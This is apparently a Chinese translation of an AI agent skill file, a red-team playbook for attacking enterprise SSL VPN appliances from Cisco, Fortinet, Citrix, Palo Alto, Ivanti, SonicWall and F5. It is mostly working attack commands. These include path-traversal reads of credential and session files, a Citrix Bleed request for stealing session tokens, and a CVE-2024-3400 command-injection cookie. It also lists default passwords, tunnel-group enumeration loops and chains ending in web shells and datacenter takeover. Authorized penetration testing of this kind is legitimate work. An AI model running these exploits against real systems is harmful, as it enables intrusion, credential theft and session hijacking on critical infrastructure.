---
name: enterprise-vpn-attack
description: External SSL VPN / remote-access appliance attack matrix — Cisco ASA/AnyConnect, Fortinet FortiGate/FortiOS, Citrix NetScaler/ADC, Palo Alto GlobalProtect, Pulse Secure / Ivanti Connect Secure, SonicWall, F5 Big-IP. Covers version fingerprinting, CVE matrix (2018-2026), AAA backend identification, default credentials, configuration-disclosure paths, pre-auth RCE/SSRF/path-traversal exploits where applicable. Built from authorized-engagement Cisco ASA testing plus 2024-2026 enterprise VPN CVE landscape. Use whenever the target's perimeter exposes any SSL VPN appliance or remote-access gateway — these are the most common initial-access points in 2024-2026 actor TTPs.
sources: authorized-engagement, public-advisories, cisa-kev
report_count: 1
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/enterprise-vpn-attack/SKILL.md](../../../../skills/enterprise-vpn-attack/SKILL.md)

## 何时使用本技能

当侦察暴露出以下信号时触发：

- `*.<client>.example/+CSCOE+/logon.html` 或类似的 `+CSCOE+` 路径 → Cisco ASA / AnyConnect
- `intranet.*` / `vpn.*` / `connect.*` / `webvpn.*` / `wc.*` / `remote.*` 子域
- 端口 443 返回登录页面，且带有 `Server: Apache` 或类似 "AnyConnect"、"FortiGate"、"NetScaler"、"GlobalProtect"、"Pulse"、"Ivanti" 的横幅
- TCP 8443 / 4443 / 10443 / 8888（常见 VPN Web 管理端口）
- HTTP 响应包含 `Set-Cookie: webvpn=`（Cisco）/ `SVPNCOOKIE=`（Fortinet）/ `NSC_AAA=`（Citrix）/ `DSAuthSession=`（Pulse）/ `BIGipServer*`（F5）

不要用于：

- 取得初始立足点后的内部横向移动（按用户边界属于范围外）
- VPN 客户端漏洞（属于不同攻击类别）
- IPsec / L2TP / OpenVPN（不同协议，并非 SSL VPN Web 栈）

---

## 厂商识别（指纹识别）

### Cisco ASA / AnyConnect

```bash
curl -skI 'https://target/+CSCOE+/logon.html' | head -10
# Look for: Set-Cookie: webvpn=; X-Frame-Options: SAMEORIGIN; CSP: ... block-all-mixed-content
# Login page contains: "AnyConnect", "CSCOE", "logon.html"
```

ASA 版本：现代版本不会在横幅中披露；需要从 JS 文件路径推断，或测试特定路径。

```bash
# Path-based version hints (older builds leaked builds in URLs)
curl -sk 'https://target/+CSCOE+/sdesktop/scan-finalize?path=test'
curl -sk 'https://target/+CSCOE+/saml/sp/metadata'         # 200 = SAML auth enabled
curl -sk 'https://target/CSCOSSLC/config-auth'             # AnyConnect handshake endpoint
```

### Fortinet FortiGate / FortiOS

```bash
curl -skI 'https://target/remote/login' | head -10
# Look for: Set-Cookie: SVPNCOOKIE=, Server header missing or "xxxxxxxx-xxxxx"
# Login page contains: "FortiGate", "Fortinet", "SSL-VPN"
```

版本：`/remote/info` 有时会泄露（较旧版本），或通过 `/login?username=` 的 302 响应判断

### Citrix NetScaler / ADC / Gateway

```bash
curl -skI 'https://target/' | head -10
# Look for: Set-Cookie: NSC_AAA=, Set-Cookie: NSC_USER=, Server: NetScaler
# Login page contains: "NetScaler", "Citrix Gateway"

# Version banner
curl -sk 'https://target/vpn/index.html' | grep -oE 'NetScaler/[0-9.]+|NS[0-9.]+'
curl -sk 'https://target/menu/neo'                # 200 if vulnerable to CVE-2019-19781 era
```

### Palo Alto GlobalProtect

```bash
curl -skI 'https://target/global-protect/login.esp' | head -10
# Look for: Set-Cookie: PHPSESSID= (yes, GP uses PHP), Server: Apache (PA-VM internal)
# Page contains: "GlobalProtect Portal", "PAN-OS"

# Version banner via login page
curl -sk 'https://target/global-protect/login.esp' | grep -oE 'GlobalProtect Portal[\s\S]{0,200}'
# Or check meta tag
curl -sk 'https://target/global-protect/login.esp' | grep -oE 'panui-[0-9.]+'
```

### Pulse Secure / Ivanti Connect Secure

```bash
curl -skI 'https://target/dana-na/auth/url_default/welcome.cgi' | head -10
# Look for: Set-Cookie: DSAuthSession=, DSPREAUTH=
# Page contains: "Pulse Secure" or "Ivanti Connect Secure"

# Version
curl -sk 'https://target/dana-na/auth/url_default/welcome.cgi' | grep -oE 'Pulse Connect Secure[^<]*|ivanti[^<]*[0-9.]+'
```

### SonicWall NetExtender / SMA

```bash
curl -skI 'https://target/cgi-bin/welcome' | head -10
# Look for: Set-Cookie: swap=, swapauth=
# Page contains: "SonicWall", "NetExtender", "SMA"
```

### F5 Big-IP / APM

```bash
curl -skI 'https://target/my.policy' | head -10
# Look for: Set-Cookie: BIGipServer*, MRHSession=
# Server: BIG-IP (sometimes)
```

---

## CVE 矩阵——预认证或认证绕过（2018-2026）

### Cisco ASA / AnyConnect

| CVE                | 受影响版本                  | 类型                             | 测试                                                                                         |
| ------------------ | --------------------------- | -------------------------------- | -------------------------------------------------------------------------------------------- |
| **CVE-2018-0296**  | 特定 9.x 之前的 ASA 版本    | 路径穿越——信息泄露（会话、配置） | `GET /+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua`             |
| **CVE-2020-3452**  | 特定补丁级别之前的 ASA、FTD | 路径穿越——文件读取               | `GET /+CSCOE+/files/file_name.html?Filename=Microsoft.Manifest+/+CSCOT+/lua/test.lua` 及变体 |
| **CVE-2023-20269** | 特定 ASA、FTD               | SSL VPN 上的认证绕过             | 针对 `/+webvpn+/index.html` 暴力枚举组 + 有效凭据组合                                        |
| **CVE-2024-20481** | RAVPN                       | 通过构造握手触发 DoS             | **红队中跳过——具破坏性**                                                                     |

```bash
# Cisco CVE-2020-3452 — file read
curl -sk 'https://target/+CSCOE+/files/file_name.html?Filename=Microsoft.Manifest+/+CSCOT+/lua/test.lua' | head -5

# Cisco CVE-2018-0296 — path traversal
curl -sk 'https://target/+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua' | head -20

# Files commonly retrievable on vulnerable ASA:
# /+CSCOE+/portal_inc.lua    (portal inclusions — may reveal local users)
# /+CSCOE+/session_password.html
# /+CSCOE+/files/files.html
```

### Fortinet FortiGate / FortiOS

| CVE                            | 受影响版本       | 类型                                           | 测试                                                                         |
| ------------------------------ | ---------------- | ---------------------------------------------- | ---------------------------------------------------------------------------- |
| **CVE-2018-13379**             | FortiOS 5.4-6.0  | 路径穿越——sslvpn_websession 文件读取           | `GET /remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession` |
| **CVE-2022-42475**             | 特定 FortiOS 7.x | 堆溢出——预认证 RCE                             | 利用较复杂；使用 `nuclei` 模板 `CVE-2022-42475` 测试                         |
| **CVE-2023-27997** (XORtigate) | 多种 FortiOS     | 堆溢出——预认证 RCE                             | 存在公开 PoC；有 nuclei 模板                                                 |
| **CVE-2024-21762**             | FortiOS 6.x-7.x  | 越界写——预认证 RCE                             | 公开 PoC；nuclei 模板 `CVE-2024-21762`                                       |
| **CVE-2024-55591**             | FortiOS 7.0-7.4  | FortiOS Node.js websocket 管理接口上的认证绕过 | 在管理接口端口上 `GET /endpoint`                                             |

```bash
# Fortinet CVE-2018-13379 — most reliably-fingerprintable file read
curl -sk --path-as-is 'https://target/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession'
# Response contains plaintext usernames + sessions if vulnerable

# Fortinet credential dump format (from CVE-2018-13379 dumps that hit pastebin in 2021):
# IP:PORT     username     password     (and others)
```

### Citrix NetScaler / ADC / Gateway

| CVE                              | 受影响版本                           | 类型                             | 测试                                                                                                        |
| -------------------------------- | ------------------------------------ | -------------------------------- | ----------------------------------------------------------------------------------------------------------- |
| **CVE-2019-19781** (Shitrix)     | 特定 ADC/Gateway 10.5-13.0           | 路径穿越 → 通过 XML 上传实现 RCE | `GET /vpn/../vpns/cfg/smb.conf`                                                                             |
| **CVE-2022-27518**               | 配置了 SAML 的 ADC/Gateway           | 预认证 RCE                       | 较复杂；使用 nuclei 测试                                                                                    |
| **CVE-2023-3519**                | 特定 NetScaler ADC/Gateway 13.0-13.1 | 通过构造 HTTP 请求实现预认证 RCE | 存在公开 PoC                                                                                                |
| **CVE-2023-4966** (Citrix Bleed) | NetScaler ADC/Gateway 13.0-14.1      | 内存泄露 → 会话令牌窃取          | 使用构造的 Host 头 `POST /oauth/idp/.well-known/openid-configuration`——过长的 Host 头会在响应中触发内存泄露 |

```bash
# Citrix Bleed (CVE-2023-4966) detection
HOST=$(python3 -c "print('A' * 24812)")
curl -sk -X POST -H "Host: $HOST" "https://target/oauth/idp/.well-known/openid-configuration" -o response.txt
# If response is large (>10KB) and contains random memory contents — vulnerable
# Session tokens often present in the memory dump

# CVE-2019-19781 file read
curl -sk --path-as-is 'https://target/vpn/../vpns/cfg/smb.conf'
```

### Palo Alto GlobalProtect

| CVE               | 受影响版本                    | 类型                 | 测试                                                                                        |
| ----------------- | ----------------------------- | -------------------- | ------------------------------------------------------------------------------------------- |
| **CVE-2024-3400** | 启用了 GP 的 PAN-OS 10.2-11.1 | 命令注入——预认证 RCE | `POST /ssl-vpn/login.esp`，携带包含 `SESSID=../../../var/log/pan/test.txt` 的构造 Cookie 头 |

```bash
# CVE-2024-3400 detection
curl -sk -X POST 'https://target/ssl-vpn/login.esp' \
  -H 'Cookie: SESSID=../../../var/log/pan/test_$(id)_test.txt' \
  --data 'jsessionid=test'
# Look for file-creation side-effect on test path — palo creates file with command output
```

### Pulse Secure / Ivanti Connect Secure / Policy Secure

| CVE                | 受影响版本                     | 类型                 | 测试                                                                                                |
| ------------------ | ------------------------------ | -------------------- | --------------------------------------------------------------------------------------------------- |
| **CVE-2019-11510** | Pulse Connect Secure 8.x-9.x   | 任意文件读取         | `GET /dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/` |
| **CVE-2021-22893** | Pulse Connect Secure 9.x       | 预认证 RCE           | 多步骤复杂利用；使用 nuclei 测试                                                                    |
| **CVE-2024-21887** | Ivanti Connect Secure 9.1-22.6 | Web 组件上的命令注入 | 使用构造请求体 `POST /api/v1/totp/user-backup-code/`                                                |
| **CVE-2023-46805** | Ivanti Connect Secure 9.1-22.6 | 认证绕过             | 与 21887 组合形成完整利用链                                                                         |

```bash
# CVE-2019-11510 — Pulse file read
curl -sk --path-as-is 'https://target/dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/'
```

### SonicWall

| CVE                | 受影响版本              | 类型             | 测试           |
| ------------------ | ----------------------- | ---------------- | -------------- |
| **CVE-2021-20016** | 特定固件的 SMA 100 系列 | SQL 注入——预认证 | 有 nuclei 模板 |
| **CVE-2024-40766** | 特定 SonicOS            | 访问控制缺陷     | 特定固件版本   |

---

## SAML SP / IdP 配置错误（始终检查）

大多数企业 VPN 现在使用 SAML 实现 SSO。检查 SP 元数据：

```bash
# Cisco ASA
curl -sk 'https://target/+CSCOE+/saml/sp/metadata' | head -50

# Fortinet
curl -sk 'https://target/remote/saml/metadata' | head -50

# Citrix
curl -sk 'https://target/saml/login' | head -30
```

注意查找：

- `AuthnRequestsSigned="false"` → 参见 `hunt-saml` 了解 XSW 利用
- `WantAssertionsSigned="false"` → 严重；可能重放断言
- 受众限制（Audience-restriction）校验缺口
- 公开的 SP 签名证书（用于重放/伪造攻击）

---

## 默认凭据（谨慎测试——有锁定风险）

| 厂商             | 用户名    | 密码       | 备注                          |
| ---------------- | --------- | ---------- | ----------------------------- |
| Cisco ASA        | admin     | cisco      | 出厂默认；生产环境少见        |
| Cisco ASA        | enable_15 | cisco      | 控制台                        |
| Fortinet         | admin     | （空）     | 出厂默认                      |
| Citrix NetScaler | nsroot    | nsroot     | 出厂默认                      |
| Citrix NetScaler | nsroot    | （序列号） | 较新固件                      |
| Palo Alto        | admin     | admin      | 出厂默认                      |
| Pulse Secure     | admin     | password   | 出厂默认；经 CIS 加固后会更改 |
| F5 Big-IP        | root      | default    | 出厂默认                      |
| F5 Big-IP        | admin     | admin      | 常见替代                      |
| SonicWall        | admin     | password   | 出厂默认                      |

⚠ 大多数企业目标已经更改了这些凭据。每个账户测试 ≤2 次尝试，以避免锁定。

---

## 组 / 隧道组枚举（Cisco 专用）

Cisco ASA 的 AAA 组有时可以在未认证的情况下枚举。

```bash
# Tunnel group enumeration via timing
for group in DefaultRAGroup DefaultWEBVPNGroup SSLVPN Employees Contractors Vendors Partners Sales Marketing IT; do
  ms=$(curl -sk --max-time 10 -o /dev/null -w "%{time_total}" \
    -X POST "https://target/+webvpn+/index.html" \
    -d "username=test&password=test&group_list=$group&tgroup=&Login=Login")
  echo "$group: ${ms}s"
done
# Larger differential timing = group exists; valid groups respond slower in some builds
```

---

## AAA 后端识别

认证失败后，观察错误响应细节：

| 响应中的模式                           | AAA 后端                              |
| -------------------------------------- | ------------------------------------- |
| `a0=2`（Cisco）                        | 未知用户                              |
| `a0=3`（Cisco）                        | 密码错误                              |
| `a0=4`（Cisco）                        | 登录受限                              |
| `a0=12`（Cisco）                       | 账户锁定                              |
| `a0=115`（Cisco）                      | 通用认证失败（LDAP/RADIUS/AD 层错误） |
| 响应体中的 AADSTS                      | 由 Entra 支撑（SAML）                 |
| `Authentication failed via RADIUS`     | RADIUS 后端                           |
| `Invalid username or password`（通用） | LDAP 或本地数据库                     |

如果流程中出现 SAML/Entra，转向 `m365-entra-attack` 技能了解凭据喷洒（credential spraying）策略。

---

## 常见探测序列（5 分钟指纹识别）

```bash
TARGET="vpn.target.com"

# Cisco
curl -skI "https://$TARGET/+CSCOE+/logon.html" 2>&1 | head -3
curl -sk "https://$TARGET/+CSCOE+/saml/sp/metadata" -o /tmp/cisco_saml.xml; ls -la /tmp/cisco_saml.xml
curl -sk --path-as-is "https://$TARGET/+CSCOE+/files/file_name.html?Filename=Microsoft.Manifest" -o /tmp/cisco_cve.html

# Fortinet
curl -skI "https://$TARGET/remote/login" 2>&1 | head -3
curl -sk --path-as-is "https://$TARGET/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession" -o /tmp/forti_cve.txt; head -c 200 /tmp/forti_cve.txt

# Citrix
curl -skI "https://$TARGET/" 2>&1 | head -3
curl -sk --path-as-is "https://$TARGET/vpn/../vpns/cfg/smb.conf" -o /tmp/citrix_cve.txt; head -c 200 /tmp/citrix_cve.txt
HOST=$(python3 -c "print('A' * 24812)")
curl -sk -X POST -H "Host: $HOST" "https://$TARGET/oauth/idp/.well-known/openid-configuration" -o /tmp/citrix_bleed.txt
wc -c /tmp/citrix_bleed.txt

# Palo Alto
curl -skI "https://$TARGET/global-protect/login.esp" 2>&1 | head -3

# Pulse / Ivanti
curl -skI "https://$TARGET/dana-na/auth/url_default/welcome.cgi" 2>&1 | head -3
curl -sk --path-as-is "https://$TARGET/dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/" -o /tmp/pulse_cve.txt; head -c 200 /tmp/pulse_cve.txt
```

---

## 用于快速研判的 Nuclei 模板

Nuclei 为上述大多数 CVE 提供了高质量模板。单条命令即可扫描：

```bash
nuclei -u https://target/ \
  -tags vpn,cisco-asa,fortinet,citrix,palo-alto,pulse-secure,sonicwall,f5 \
  -severity high,critical -rl 5
```

添加 `-as`（自动扫描）可获得更广泛的漏洞覆盖，但速度更慢。

---

## 操作纪律

- **剥离横幅的服务器（不披露版本）** 是很好的纵深防御——即使未发现 CVE，也应记录为正向发现项
- **自我限速**——这些设备通常会将每个请求记录到 SIEM。保持耐心节奏，并加入抖动时序。
- **SAML 元数据是匿名的**——把它拉取下来。它是关于 AAA 后端的情报。
- **未经明确许可，不要在红队中运行预认证 RCE PoC**——意外弄坏 VPN 集中器对客户是灾难性的。先做仅检测的测试，获得许可后再升级。
- **记录 AAA 后端识别结果**——了解 ASA 是通过 RADIUS 转到本地，还是通过 SAML 转到 Entra，会改变下游攻击路径。

---

## 衔接相邻技能

- `m365-entra-attack`——当 AAA 后端是 Entra SAML 时；凭据喷洒策略可直接沿用
- `hunt-saml`——如果 SAML SP 配置错误，可进行 XSW / 签名剥离
- `mid-engagement-ir-detection`——此类设备会产生嘈杂日志；留意评估中途部署的 IPS 规则
- `redteam-mindset`——横幅被剥离 ≠ "不存在漏洞"；通过行为指纹继续挖掘

---

## 反模式

- **不要仅凭某一 CVE 路径返回 404 就断定“已打补丁”**——补丁部署并不均匀；每个厂商至少测试 3+ 个 CVE
- **不要只相信版本横幅**——设备厂商经常在不提升版本号的情况下向后移植修复
- **不要在未限速的情况下运行重量级 nuclei 扫描**——这些设备属于关键基础设施
- **不要一上来就尝试所有 CVE PoC 来做指纹识别**——先从非破坏性的 HEAD + 版本横幅探测开始
- **不要跳过 SAML 元数据**——即使设备已打补丁，SAML SP 配置错误本身就是独立的攻击面

---

## 相关技能与利用链

- **`hunt-rce`**——每一款主流 VPN 设备（Pulse Secure、Fortinet、Citrix、Ivanti、Palo Alto）在过去 24 个月内都出现过预认证路径穿越到 RCE 的漏洞。利用链原语：VPN 设备 CVE（例如 Ivanti ICS CVE-2024-21887、Citrix Bleed CVE-2023-4966、Fortinet CVE-2024-21762）→ `hunt-rce` 预认证路径穿越 → 任意文件写入 Web 根目录 → 请求该文件 → 以 `root` 身份获得 Web shell → 提取 VPN 配置 + LDAP bind 凭据。
- **`hunt-saml`**——VPN SAML SP 配置错误即使在完全打补丁的设备上也会持续存在。利用链原语：设备已针对最新 CVE 打补丁但 `/saml/metadata` 可达 → 识别 IdP 指纹 → 对 IdP 执行 `hunt-saml` XSW 或注释注入 → 伪造断言 → 无需密码/MFA 即建立 VPN 会话。
- **`vmware-vcenter-attack`**——VPN 立足之后，自然的下一步跳板是 vCenter。利用链原语：VPN Web shell → 从 VPN 设备配置中提取凭据（LDAP bind、RADIUS 共享密钥）→ 复用于内部 vCenter → 若范围允许，使用 `vmware-vcenter-attack` → 接管数据中心。
- **`hunt-ntlm-info`**——部分 VPN 设备会在管理路径上暴露匿名 NTLM。利用链原语：VPN 管理门户 NTLM Type-2 捕获 → `hunt-ntlm-info` AV_PAIR 解码 → 内部 AD 森林名 → 对同步租户执行 `m365-entra-attack` Entra 喷洒。
- **`mid-engagement-ir-detection`** + **`redteam-report-template`**——VPN 设备 CVE 利用噪音很大；SOC 修补很快。利用链原语：确认 CVE → 通过 `mid-engagement-ir-detection` 采集基线 → 若设备在测试中途更新，则把已修补状态采集为第二个发现项 → 让两个发现项都通过 `triage-validation` → 使用 `redteam-report-template` 打包，并明确说明关键基础设施背景。
